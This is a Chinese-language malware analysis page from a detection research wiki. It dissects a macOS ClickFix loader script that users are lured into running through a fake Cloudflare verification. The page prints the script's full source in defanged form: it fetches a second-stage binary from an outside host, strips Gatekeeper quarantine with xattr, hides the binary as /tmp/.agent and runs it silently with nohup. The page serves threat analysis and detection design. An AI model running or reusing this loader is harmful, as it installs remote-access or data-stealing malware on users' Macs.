---
title: "macOS 2026-12 实时 ClickFix 终端载荷脚本 c.sh（伪 Cloudflare ?ray-id= + xattr 剥离隔离 + /tmp/.agent 隐身驻留实样）"
type: sample-analysis
track: "高危权限诱导"
platform: "macOS"
family: "macOS-ClickFix-AgentLoader"
sha256: "3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb"
first_seen: "2026-12-06"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\3678e6c4d4334e04\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip"
parent_page: "[APT] Evasive Panda祈愿法会水坑注入jQuery渲染假Chrome崩溃修复按钮投递新签证书macOS包剥离隔离驻留SafariBrower案.md"
attack_surface: ["macOS-Terminal-ClickFix-Shell", "macOS-Gatekeeper-Quarantine-Strip"]
coercion_mechanisms: ["fake-cloudflare-rayid-verification-terminal-paste"]
evasion_techniques: ["cloudflare-ray-id-query-camouflage", "xattr-quarantine-removal", "atomic-pid-staging-to-hidden-tmp-dotagent", "nohup-stdio-silenced-background-exec"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# macOS 2026-12 实时 ClickFix 终端载荷脚本 c.sh（伪 Cloudflare ?ray-id= + xattr 剥离隔离 + /tmp/.agent 隐身驻留实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb` |
| **归档 SHA-256（MalwareBazaar）** | `3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb` |
| **原始文件名 / 类型** | `c` / `sh`（`272` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `macOS` / `macOS-ClickFix-AgentLoader` |
| **首次捕获日期 / 情报标签** | `2026-12-06` / `sh` |
| **本地解包实样路径** | [3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/3678e6c4d4334e04/3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\3678e6c4d4334e04\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh`) |
| **本地原始加密归档路径** | [3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip`) |
| **挂载父页面** | [[[APT] Evasive Panda祈愿法会水坑注入jQuery渲染假Chrome崩溃修复按钮投递新签证书macOS包剥离隔离驻留SafariBrower案]] |

## 2. 实样深度逆向摘要

2026-12-06 实时捕获的 272 字节极简高危 **macOS 终端载荷安装脚本 `c`**（`3678e6c4`）。该脚本典型服务于 macOS 版 ClickFix（诱骗用户复制 `curl ... | bash` 在 Terminal.app 运行）：以 `set -euo pipefail` 保证静默稳定，从伪造 Cloudflare 追踪参数 **`hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz`** 拉取二阶段 Mach-O 至临时 PID 文件 `/tmp/[.]agent.$$`，执行 `chmod +x` 并调用 **`xattr -d com.apple.quarantine`** 剥离 macOS Gatekeeper 隔离属性，再原子重命名为隐藏文件 **`/tmp/[.]agent`** 并用 `nohup ... >/dev/null 2>&1 &` 后台脱壳驻留。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`sh` / `272` 字节
- **文件头魔数**：`0x23212f62`
- **提取网络指标（已去活）**：`hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz`
- 完整 272 字节源码实证：`dest="/tmp/[.]agent"; stage="${dest}[.]$$"; curl -fsSL -4 "hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz" -o "$stage"; chmod +x "$stage"; xattr -d com[.]apple[.]quarantine "$stage"; mv -f "$stage" "$dest"; nohup "$dest" >/dev/null 2>&1 &`。
- 伪造 Cloudflare Ray-ID 提升网络流量伪装度，并利用原子重命名躲避部分文件监控竞态。

## 4. 真实诱导与攻击链还原

网页端 ClickFix 诱骗 Mac 用户在 Terminal 粘贴 `curl | bash` -> 执行本脚本拉取未公证 Mach-O -> `xattr -d com.apple.quarantine` 绕过 Gatekeeper -> 隐藏为 `/tmp/.agent` 后台持久运行窃密/远控载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 Shell 脚本内“下载至 `/tmp/.*` + `chmod +x` + `xattr -d com.apple.quarantine` + `nohup`”组合 100% 静态判黑；`HSDR` 在 Terminal/bash 剥离隔离属性并执行 `/tmp` 隐藏文件时强制熔断。
